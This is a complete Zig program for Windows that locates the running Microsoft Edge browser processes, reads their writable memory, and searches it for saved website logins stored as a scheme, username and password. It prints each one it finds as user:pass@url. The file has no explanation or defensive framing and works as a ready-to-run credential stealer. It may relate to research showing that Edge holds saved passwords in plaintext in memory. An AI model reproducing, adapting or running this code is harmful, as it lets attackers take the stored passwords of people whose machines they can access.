const std = @import("std");

const edge_w = std.unicode.utf8ToUtf16LeStringLiteral("msedge.exe");

const win   = @cImport({
    @cDefine("WIN32_LEAN_AND_MEAN", "");
    @cInclude("windows.h");
    @cInclude("tlhelp32.h");
    @cInclude("processthreadsapi.h");

});

const Proc = struct { pid: u32, ppid: u32 };

fn findRootsInGroup(alloc: std.mem.Allocator, edges: []const Proc) !std.ArrayList(u32) {
    var roots: std.ArrayList(u32) = .empty;   

    for(edges) |item|{
        const has_edge_parent = blk: {
            for (edges) |other| {
                if (item.ppid == other.pid) break :blk true;
            }
            break :blk false;
        };
        if (!has_edge_parent) try roots.append(alloc,item.pid);
    }
    return roots;
}

fn isEdge(entry: *const win.PROCESSENTRY32W) bool {
    const len = std.mem.indexOfScalar(u16, &entry.szExeFile, 0) orelse entry.szExeFile.len;
    const name = entry.szExeFile[0..len];
    return std.mem.eql(u16, name, edge_w);
}

fn scanProcess(alloc: std.mem.Allocator, pid: u32) !void {
    const hnd = win.OpenProcess(win.PROCESS_QUERY_INFORMATION | win.PROCESS_VM_READ, 0, pid) orelse {
        std.debug.print("OpenProcess failed for pid {}: error {}\n",.{pid, win.GetLastError() }); 
        return;
    };
    defer _ = win.CloseHandle(hnd);

    var buf: std.ArrayList(u8) = .empty;
    defer buf.deinit(alloc);

    var seen: std.StringHashMap(void) = .init(alloc);
    defer seen.deinit();


    var addr: usize = 0;
    var mbi: win.MEMORY_BASIC_INFORMATION = undefined;

    while (win.VirtualQueryEx(hnd, @ptrFromInt(addr), &mbi, @sizeOf(@TypeOf(mbi))) != 0) {
        const is_committed = mbi.State == win.MEM_COMMIT;
        const is_rw = (mbi.Protect & win.PAGE_READWRITE) != 0;
        const is_guard = (mbi.Protect & win.PAGE_GUARD) != 0;

        if (is_committed and is_rw and !is_guard) {
            try buf.resize(alloc, mbi.RegionSize);
            var n_read: usize = 0;
            const ok = win.ReadProcessMemory(
                hnd,
                mbi.BaseAddress,
                buf.items.ptr,
                mbi.RegionSize,
                &n_read,
            );
            if (ok != 0 and n_read > 0) {
                try scanBuffer(buf.items[0..n_read], pid, &seen,alloc);

            }
        }

        addr = @intFromPtr(mbi.BaseAddress) + mbi.RegionSize;
        if (mbi.RegionSize == 0) break;

    }

}

fn dumpAndFail(buf: []const u8, http_start: usize, reason: []const u8) ?[]const u8 {
    std.debug.print("{s}\n", .{reason});
    const dump_start = if (http_start > 256) http_start - 256 else 0;
    for (buf[dump_start..http_start], 0..) |b, idx| {
        std.debug.print("{x:0>2} ", .{b});
        if ((idx + 1) % 32 == 0) std.debug.print("\n", .{});
    }
    std.debug.print("\n", .{});
    return null;
}

fn findUrl(buf: []const u8, http_start: usize) ?[]const u8 {
    if (http_start == 0) return null;

    var i: usize = http_start;
    while (i > 0) {
        const b = buf[i - 1];
        const is_url_byte = std.ascii.isAlphanumeric(b) or
            b == '.' or b == '-' or b == '_' or b == '/' or 
            b == ':' or b == '?' or b == '=' or b == '&' or
            b == '%' or b == '+' or b == '#' or b == '~';
        if (!is_url_byte) break;
        i -= 1;
    }

    const url = buf[i..http_start];
    if (url.len == 0 or url.len > 2048) return null;
    return url;
}

fn scanBuffer(buf: []const u8, pid: u32, seen: *std.StringHashMap(void), alloc: std.mem.Allocator) !void {
    var i: usize = 1;
    while (i + 8 < buf.len) : (i += 1) {
        if (!std.ascii.isAlphabetic(buf[i - 1])) continue;
        if (!std.mem.startsWith(u8, buf[i..], "http")) continue;

        var p = i + 4;
        if (p < buf.len and buf[p] == 's') p += 1;
        if (p >= buf.len or buf[p] != ' ') continue;
        p += 1;

        const user_start = p;
        while (p < buf.len and isUsernameByte(buf[p])) p += 1;
        if (p == user_start or p >= buf.len or buf[p] != ' ') continue;
        const user = buf[user_start..p];
        p += 1;

        const pass_start = p;
        while (p < buf.len and isPasswordByte(buf[p])) p += 1;
        if (p == pass_start or p + 1 >= buf.len) continue;
        if (buf[p] != ' ' or buf[p + 1] != 0) continue;
        const pass = buf[pass_start..p];

        const url = findUrl(buf, i) orelse "<unknown>";

        const key = try std.fmt.allocPrint(alloc, "{s}|{s}|{s}", .{ url, user, pass });
        if (seen.contains(key)) {
            alloc.free(key);
            continue;
        }
        try seen.put(key, {});
        std.debug.print("pid {}: {s}:{s}@{s}\n", .{ pid, user, pass, url });
    }
}

fn isUsernameByte(b: u8) bool {
    return std.ascii.isAlphanumeric(b) or
        b == '-' or b == '_' or b == '.' or b == '@' or b == '?' or
        b >= 0x80;
}

fn isPasswordByte(b: u8) bool {
    return b > 0x20 and b != 0x7f;
}

pub fn main(init: std.process.Init) !void {
    const arena: std.mem.Allocator = init.arena.allocator();


    const snapshot = win.CreateToolhelp32Snapshot(win.TH32CS_SNAPPROCESS,0);
    if (snapshot == win.INVALID_HANDLE_VALUE) {
        return error.SnapshotFailed;
    }
    defer _ = win.CloseHandle(snapshot);

    var entry: win.PROCESSENTRY32W = undefined;
    entry.dwSize = @sizeOf(win.PROCESSENTRY32W);

    var edges: std.ArrayList(Proc) = .empty;

    var ok = win.Process32FirstW(snapshot,&entry);
    while (ok != win.FALSE) : (ok = win.Process32NextW(snapshot, &entry)) {
        if(!isEdge(&entry))continue;
        try edges.append(arena, .{ 
            .pid = entry.th32ProcessID,
            .ppid = entry.th32ParentProcessID,
        });
    }

    const roots = try findRootsInGroup(arena,edges.items);
    for(roots.items) |pid|{
        try scanProcess(arena, pid);
    }
}
